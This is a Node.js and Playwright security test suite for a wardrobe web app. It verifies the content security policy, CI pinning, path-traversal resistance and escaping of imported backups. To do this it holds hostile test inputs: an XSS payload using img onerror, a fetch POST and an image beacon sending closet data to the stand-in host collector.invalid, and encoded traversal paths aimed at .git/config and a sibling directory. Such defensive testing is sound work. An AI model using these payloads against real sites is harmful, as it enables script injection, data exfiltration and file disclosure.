// Hostile but synthetic input. Each check covers one control in SECURITY.md.
const assert = require("node:assert/strict");
const crypto = require("node:crypto");
const fs = require("node:fs");
const http = require("node:http");
const os = require("node:os");
const path = require("node:path");
const { spawn } = require("node:child_process");
const { loadPlaywright, fixture, serve } = require("./verify-fit-roulette-v1.6.2-ui.js");

const root = path.resolve(__dirname, "..");
const read = (file) => fs.readFileSync(path.join(root, file), "utf8").replace(/\r\n/g, "\n");
const PAYLOAD = `"'><img data-xss src=x onerror="window.__xss=1"></option></select><b data-xss>`;
const NOW = new Date("2026-09-03T16:00:00Z");

function policy() {
  const html = read("index.html");
  const tag = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/);
  assert(tag, "index.html has no Content-Security-Policy.");
  assert(tag.index < html.search(/<(script|link|style)\b/), "The policy must come before anything it governs.");
  const rules = Object.fromEntries(tag[1].split(";").map((rule) => rule.trim().split(/\s+/)).map(([name, ...values]) => [name, values]));
  const inline = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((match) => `'sha256-${crypto.createHash("sha256").update(match[1]).digest("base64")}'`);
  assert.deepEqual(rules["script-src"], ["'self'", ...inline], `script-src must allow only this origin and the current inline script: ${inline.join(" ")}`);
  assert.deepEqual(rules["default-src"], ["'none'"]);
  assert.deepEqual(rules["connect-src"], ["'self'", "https://api.open-meteo.com"], "Closet data must have nowhere else to go.");
  assert.deepEqual(rules["img-src"], ["'self'", "data:"]);
  for (const name of ["base-uri", "form-action"]) assert.deepEqual(rules[name], ["'none'"], `${name} must be closed.`);
  assert(!/\son[a-z]+\s*=/i.test(html), "Inline event handlers are not allowed.");
}

function workflow() {
  const ci = read(".github/workflows/ci.yml");
  const uses = [...ci.matchAll(/uses:\s*(\S+)/g)].map((match) => match[1]);
  assert(uses.length && uses.every((name) => /@[0-9a-f]{40}$/.test(name)), "Pin every action to a full commit.");
  assert(!/pull_request_target|workflow_run|secrets\./.test(ci), "CI must not give a pull request secrets or write access.");
  assert.match(ci, /permissions:\n  contents: read\n/);
  assert(!/:\s*write\b/.test(ci));
  const { packages } = JSON.parse(read("package-lock.json"));
  for (const [name, entry] of Object.entries(packages).filter(([key]) => key)) {
    assert(entry.resolved.startsWith("https://registry.npmjs.org/") && entry.integrity.startsWith("sha512-"), `${name} must come from npm with a hash.`);
    assert(!entry.hasInstallScript, `${name} wants to run a script at install time.`);
  }
}

// Every free-text field a backup can carry, including saved snapshots that the
// schema deliberately keeps as they were.
function hostileBackup() {
  const state = fixture();
  const names = new Map(state.wardrobe.map((item, at) => [item.id, `${at}${PAYLOAD}`]));
  state.wardrobe.forEach((item) => Object.assign(item, {
    id: names.get(item.id), name: `${item.name}${PAYLOAD}`, primaryColor: `${item.primaryColor}${PAYLOAD}`, secondaryColor: PAYLOAD,
    pattern: "striped", labels: [PAYLOAD], notes: PAYLOAD, lastWorn: PAYLOAD, createdAt: PAYLOAD, updatedAt: PAYLOAD,
    review: { status: "needs_review", reasons: [PAYLOAD], reviewedAt: PAYLOAD }
  }));
  state.history.forEach((record, at) => {
    record.id = `${at}${PAYLOAD}`;
    record.note = PAYLOAD;
    record.itemIds = record.itemIds.map((id) => names.get(id) || PAYLOAD);
    record.itemSnapshots = record.itemSnapshots.map((item) => ({ ...item, id: names.get(item.id), name: PAYLOAD, primaryColor: PAYLOAD, labels: [PAYLOAD] }));
  });
  const [first] = state.history;
  const everyField = Object.fromEntries(Object.keys(state.wardrobe[0]).map((key) => [key, PAYLOAD]));
  state.history.push(
    { ...first, id: `date${PAYLOAD}`, date: PAYLOAD },
    { ...first, id: `day${PAYLOAD}`, date: `2026-09-02${PAYLOAD}` },
    { ...first, id: `raw${PAYLOAD}`, date: "2026-09-02T12:00:00", itemIds: [PAYLOAD], itemSnapshots: [everyField] },
    { ...first, id: `mixed${PAYLOAD}`, date: "2026-09-02T13:00:00", itemSnapshots: first.itemSnapshots.map((item) => ({ ...everyField, id: item.id, category: item.category })) }
  );
  state.bannedCombos = [{ id: PAYLOAD, itemIds: [...names.values()].slice(0, 2), createdAt: PAYLOAD }];
  state.feedback = [{ id: PAYLOAD, reason: PAYLOAD, note: PAYLOAD, itemIds: [PAYLOAD] }];
  state.pickerRecord = {
    events: [{ type: PAYLOAD, at: PAYLOAD, reason: PAYLOAD, items: [PAYLOAD] }], washing: [names.get("top-two"), PAYLOAD],
    today: { date: "2026-09-03", occasion: PAYLOAD, status: "ready", logId: PAYLOAD, lockedId: PAYLOAD, items: [PAYLOAD], seen: [[PAYLOAD]] }
  };
  return JSON.stringify(state);
}

async function openPage(browser, url, options = {}) {
  const context = await browser.newContext({ viewport: { width: 393, height: 852 }, serviceWorkers: "block", ...options });
  await context.addInitScript((state) => {
    window.__FIT_ROULETTE_TESTING__ = true;
    window.__violations = [];
    document.addEventListener("securitypolicyviolation", (event) => window.__violations.push(`${event.effectiveDirective} ${event.blockedURI}`));
    if (!localStorage.getItem("fitRoulette.v1")) localStorage.setItem("fitRoulette.v1", state);
  }, JSON.stringify(fixture()));
  const page = await context.newPage();
  page.setDefaultTimeout(8000);
  const errors = [];
  page.on("pageerror", (error) => errors.push(error.message));
  await page.clock.setFixedTime(NOW);
  await page.goto(url);
  return { context, page, errors };
}

// Visit everything that renders closet data. Returns the places where a value
// from the closet became live markup.
async function tour(page) {
  const leaks = [];
  const look = async (place) => { if (await page.locator("[data-xss]").count()) leaks.push(place); };
  const show = async (name) => { await page.evaluate((screen) => window.__fitRouletteTest.setActiveScreen(screen), name); await look(name); };
  await show("generate");
  if (await page.locator(".swap-button").count()) {
    await page.locator(".swap-button").first().click();
    await look("swap");
    await page.click("#closeSwapDialogBtn");
  }
  await page.click("#weatherPill");
  await look("weather and starting piece");
  await page.click("#closeAdjustBtn");
  await show("closet");
  await page.click("#closetDensityBtn");
  await look("closet details");
  await page.evaluate(() => window.__fitRouletteTest.openItemDialog(window.__fitRouletteTest.getState().wardrobe[0].id));
  await page.evaluate(() => document.querySelectorAll("#itemDialog details").forEach((node) => { node.open = true; }));
  await look("item editor");
  await page.evaluate(() => window.__fitRouletteTest.closeItemDialog());
  await show("history");
  await page.click("#historyLayout");
  await look("history list");
  if (await page.locator("#historyFlagged").isVisible()) { await page.click("#historyFlagged"); await look("history dates to check"); }
  await page.fill("#historySearch", "img");
  await look("history search");
  await page.click("#manualLogHistoryBtn");
  await page.evaluate(() => document.querySelectorAll("#manualItemPicker input").forEach((node) => node.click()));
  await look("manual log");
  await page.evaluate(() => document.querySelector("#manualLogDialog").close());
  await show("insights");
  await page.evaluate(() => document.querySelectorAll("#screen-insights details").forEach((node) => { node.open = true; }));
  await page.locator("#runCoverageBtn").evaluate((node) => node.click());
  await page.locator("#insightsCoverage .insight-card:not(.empty-state)").first().waitFor({ state: "attached" });
  await page.locator("#runEvaluationBtn").evaluate((node) => node.click());
  await page.locator("#insightsEvaluation .insight-card:not(.empty-state)").first().waitFor({ state: "attached" });
  await look("insights");
  await show("settings");
  return leaks;
}

// Escaping has to hold by itself, so this page runs without the policy.
async function hostileImport(browser, url) {
  const { context, page, errors } = await openPage(browser, url, { bypassCSP: true });
  try {
    page.on("dialog", (dialog) => dialog.accept());
    await page.locator("#importFile").setInputFiles({ name: "hostile.json", mimeType: "application/json", buffer: Buffer.from(hostileBackup()) });
    await page.locator("#toastText").filter({ hasText: "Backup imported" }).waitFor({ state: "attached" });
    assert.deepEqual(await tour(page), [], "Closet text became markup.");
    await page.reload();
    assert.deepEqual(await tour(page), [], "Saved closet text became markup after a reload.");
    assert.equal(await page.evaluate(() => window.__xss), undefined, "Imported text ran as script.");
    assert.deepEqual(errors, []);
  } finally { await context.close(); }
}

async function enforcement(browser, url) {
  const { context, page, errors } = await openPage(browser, url);
  try {
    await context.route((target) => !target.href.startsWith(url), (route) => route.fulfill({ json: {}, headers: { "access-control-allow-origin": "*" } }));
    assert.deepEqual(await tour(page), []);
    const learned = await page.evaluate(() => new Promise((resolve, reject) => {
      const worker = new Worker("./learn-worker.js");
      worker.onmessage = (event) => { worker.terminate(); resolve(event.data.run); };
      worker.onerror = () => reject(new Error("The learning worker did not start."));
      worker.postMessage({ run: 7, choices: [], pairRelationships: [] });
    }));
    assert.equal(learned, 7);
    assert.equal(await page.evaluate(() => fetch("https://api.open-meteo.com/v1/forecast").then((response) => response.ok)), true, "Weather must stay reachable.");
    assert.deepEqual(await page.evaluate(() => window.__violations), [], "Normal use must not break the policy.");
    const blocked = await page.evaluate(async () => {
      const probe = document.createElement("div");
      probe.innerHTML = '<img src="x" onerror="window.__xss=1">';
      document.body.append(probe);
      const script = document.createElement("script");
      script.textContent = "window.__xss=1";
      document.body.append(script);
      const sent = await fetch("https://collector.invalid/", { method: "POST", body: "closet" }).then(() => true, () => false);
      const beacon = await new Promise((resolve) => {
        const image = new Image();
        image.onload = () => resolve(true);
        image.onerror = () => resolve(false);
        image.src = "https://collector.invalid/x.png";
      });
      await new Promise((resolve) => setTimeout(resolve, 200));
      return { ran: window.__xss === 1, sent, beacon, reported: window.__violations.length };
    });
    assert.deepEqual({ ...blocked, reported: blocked.reported >= 3 }, { ran: false, sent: false, beacon: false, reported: true });
    assert.deepEqual(errors, []);
  } finally { await context.close(); }
}

// Only the app page may become the page that opens offline.
async function offlineShell(browser, url) {
  const { context, page } = await openPage(browser, url, { serviceWorkers: "allow" });
  try {
    await page.waitForFunction(() => navigator.serviceWorker.controller?.state === "activated");
    for (const other of ["missing-page", "REVIEW.md", "package.json"]) {
      await page.goto(url + other).catch(() => {});
      await page.waitForTimeout(150);
      await context.setOffline(true);
      await page.goto(url);
      assert.equal(await page.title(), "Fit Roulette", `Visiting ${other} replaced the offline app.`);
      await context.setOffline(false);
    }
  } finally { await context.close(); }
}

// The preview server must stay inside the project and survive a bad request.
async function previewServer() {
  const base = fs.mkdtempSync(path.join(os.tmpdir(), "fit-roulette-serve-"));
  let child;
  try {
    fs.mkdirSync(path.join(base, "app", "codex-tools"), { recursive: true });
    fs.mkdirSync(path.join(base, "app", ".git"));
    fs.mkdirSync(path.join(base, "app-private"));
    fs.copyFileSync(path.join(__dirname, "serve-fit-roulette.js"), path.join(base, "app", "codex-tools", "serve.js"));
    fs.writeFileSync(path.join(base, "app", "index.html"), "shell");
    fs.writeFileSync(path.join(base, "app", ".git", "config"), "private");
    fs.writeFileSync(path.join(base, "app-private", "x.txt"), "private");
    child = spawn(process.execPath, [path.join(base, "app", "codex-tools", "serve.js"), "0"], { stdio: ["ignore", "pipe", "ignore"] });
    const port = await new Promise((resolve, reject) => {
      child.stdout.on("data", (data) => { const match = String(data).match(/:(\d+)\s*$/); if (match) resolve(Number(match[1])); });
      child.once("exit", () => reject(new Error("The preview server stopped.")));
    });
    const get = (target) => new Promise((resolve, reject) => {
      http.get({ host: "127.0.0.1", port, path: target }, (response) => {
        let body = "";
        response.on("data", (data) => { body += data; }).on("end", () => resolve([response.statusCode, body]));
      }).on("error", reject);
    });
    assert.deepEqual(await get("/"), [200, "shell"]);
    for (const target of ["/%2e%2e%2fapp-private/x.txt", "/%2e%2e%5capp-private%5cx.txt", "/.git/config", "/%2egit/config", "/GIT~1/config"]) {
      const [status, body] = await get(target);
      assert(status >= 400 && !body.includes("private"), `${target} was served.`);
    }
    for (const target of ["/%", "/%00", "/index.html%00.png"]) assert.equal((await get(target))[0], 400, target);
    assert.deepEqual(await get("/"), [200, "shell"], "A malformed address must not stop the server.");
  } finally {
    if (child && child.exitCode === null) { child.kill(); await new Promise((resolve) => child.once("exit", resolve)); }
    fs.rmSync(base, { recursive: true, force: true });
  }
}

(async () => {
  const failures = [];
  const run = async (name, check) => {
    try { await check(); console.log("PASS", name); }
    catch (error) { failures.push(name); console.error("FAIL", name, "\n", error); }
  };
  await run("content security policy", policy);
  await run("CI and dependencies", workflow);
  await run("preview server", previewServer);
  const { chromium, webkit } = loadPlaywright();
  const server = await serve();
  const url = `http://127.0.0.1:${server.address().port}/`;
  try {
    for (const type of [chromium, webkit]) {
      const browser = await type.launch();
      try {
        await run(`hostile backup, ${type.name()}`, () => hostileImport(browser, url));
        await run(`policy enforcement, ${type.name()}`, () => enforcement(browser, url));
        // Playwright drives service workers and offline mode only in Chromium.
        if (type === chromium) await run("offline shell", () => offlineShell(browser, url));
      } finally { await browser.close(); }
    }
  } finally { server.close(); }
  if (failures.length) throw new Error(`Failed: ${failures.join(", ")}`);
})().catch((error) => { console.error(error.message); process.exitCode = 1; });
